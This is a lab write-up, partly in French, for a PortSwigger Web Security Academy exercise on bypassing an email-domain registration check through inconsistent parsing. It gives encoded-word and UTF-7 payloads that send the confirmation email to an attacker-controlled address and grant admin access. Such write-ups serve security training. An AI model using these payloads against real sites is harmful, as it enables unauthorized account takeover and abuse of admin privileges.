---
description: >-
  Bypassing Access Controls by Inconsistent Parsing of Email Addresses notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: lightbulb
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Bypassing Access Controls by Inconsistent Parsing of Email Addresses

### Bypassing Access Controls Using Email Address Parsing Discrepancies

{% embed url="https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-bypassing-access-controls-using-email-address-parsing-discrepancies" %}

#### Lab Description

This lab implements e-email address validation to prevent registration with unauthorized domains. \
However, there is an inconsistency between the application-side validation logic and the library used to actually interpret email addresses.

Using this difference in parsing, it is possible to sign up with an external email address while bypassing the restriction on the authorized domain, then access admin features and delete user **carlos**.

<figure><img src="../../.gitbook/assets/{A30B519C-BDA0-4443-9FDD-5282BFBEA35E}.png" alt=""><figcaption></figcaption></figure>

#### Contrainte Sur L’inscription

When attempting to register with a classic address like:

```
test@jord4n.pro
```

The application refuses registration and states that only addresses belonging to the following domain are allowed:

```
ginandjuice.shop
```

<figure><img src="../../.gitbook/assets/{A5BD5BEB-EF19-4914-93F5-E61D00C9502C}.png" alt=""><figcaption></figcaption></figure>

A legitimate registration with this domain then triggers a confirmation email:

```
Please check your emails for your account registration link
```

<figure><img src="../../.gitbook/assets/{60489A7B-5F54-45E9-A387-952C9FE53DB8}.png" alt=""><figcaption></figcaption></figure>

It is therefore necessary to receive this e-mail to finalize the registration.

{% embed url="https://portswigger.net/research/splitting-the-email-atom" %}

#### Origin of Vulnerability

<figure><img src="../../.gitbook/assets/image (194).png" alt=""><figcaption></figcaption></figure>

The fault is based on the use of a **Encoded-word** (RFC 2047), the format of which is as follows:

```bash
=?<charset>?<encoding>?<encoded-text>?=
```

This mechanism allows to encode certain parts of an email address.

The application validator rejects some encodings, while the final e-mail parser correctly interprets them.

#### Blocage Initial

A simple encoding attempt in UTF-8 (quoted-printable) is blocked by the WAF:

```bash
=?utf-8?q?=61=62=63?=@ginandjuice.shop
```

Answer

```bash
Registration blocked for security reasons
```

<figure><img src="../../.gitbook/assets/{325666A1-4BCE-4A2E-9FE4-FB626AD43AE9}.png" alt=""><figcaption></figcaption></figure>

#### By-pass Technique

To bypass this filtering, **UTF-7 encoding with Base64** is used.

Principe :

* Encode a character in UTF-16

{% embed url="https://gchq.github.io/CyberChef/#recipe=Encode_text(" %}

<figure><img src="../../.gitbook/assets/{6A6E4381-B010-4CA5-AC1A-F12DA40DA498}.png" alt=""><figcaption></figcaption></figure>

* Convert this result to Base64

{% embed url="https://gchq.github.io/CyberChef/#recipe=Encode_text(" %}

<figure><img src="../../.gitbook/assets/{AF647B10-FDF7-4366-A51A-81F8C1C9BA3A}.png" alt=""><figcaption></figcaption></figure>

* Use in an Encoded-word UTF-7

Example of character encoding `a`:

* UTF-16 → Base64 : `AGE=`

Payload minimal fonctionnel :

```bash
=?utf-7?&AGE-=?=@ginandjuice.shop
```

This value is accepted by the validation logic.

<figure><img src="../../.gitbook/assets/{39966655-6720-4B2A-81DA-139FCC8A9824}.png" alt=""><figcaption></figcaption></figure>

#### Full Operation with a Controlled Address

Adresse de l’attaquant :

```bash
attacker@exploit-0ad8006c04c7300d8050fcb8013600a0.exploit-server.net
```

Construction du payload :

* `&AEA-` represents `@`
* `&ACA-` represents a space, preventing a strict interpretation of the final domain

<figure><img src="../../.gitbook/assets/{5B9D15F5-8F74-45F9-B06F-B4482B9CD336}.png" alt=""><figcaption></figcaption></figure>

Final Payload used when registering:

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash"><strong>=?utf-7?q?jordan&#x26;AEA-exploit-0ad8006c04c7300d8050fcb8013600a0.exploit-server.net&#x26;ACA-?=@ginandjuice.shop
</strong></code></pre>

<figure><img src="../../.gitbook/assets/{CE5D56A6-DCDF-48F9-A659-2663DA9DAD33}.png" alt="" width="563"><figcaption></figcaption></figure>

Address actually interpreted by the email server:

```bash
jordan@exploit-0ad8006c04c7300d8050fcb8013600a0.exploit-server.net @ginandjuice.shop
```

<figure><img src="../../.gitbook/assets/{DF3E8F90-B1D8-4847-8AAD-CE383A0B9E27}.png" alt=""><figcaption></figcaption></figure>

#### Result

* L’application valide l’adresse car elle se termine par `@ginandjuice.shop`

<figure><img src="../../.gitbook/assets/{5F863F7F-DE66-4C63-B07F-D8DEDD642BEA}.png" alt=""><figcaption></figcaption></figure>

* Email server sends email to attacker-controlled address
* Confirmation link received
* Registration is successfully completed
* Access to the application is obtained
* Administrative actions become possible, including removal of user **carlos**

<figure><img src="../../.gitbook/assets/{0F9E86D6-7510-45AB-A85D-39F085EA0BB1}.png" alt=""><figcaption></figcaption></figure>
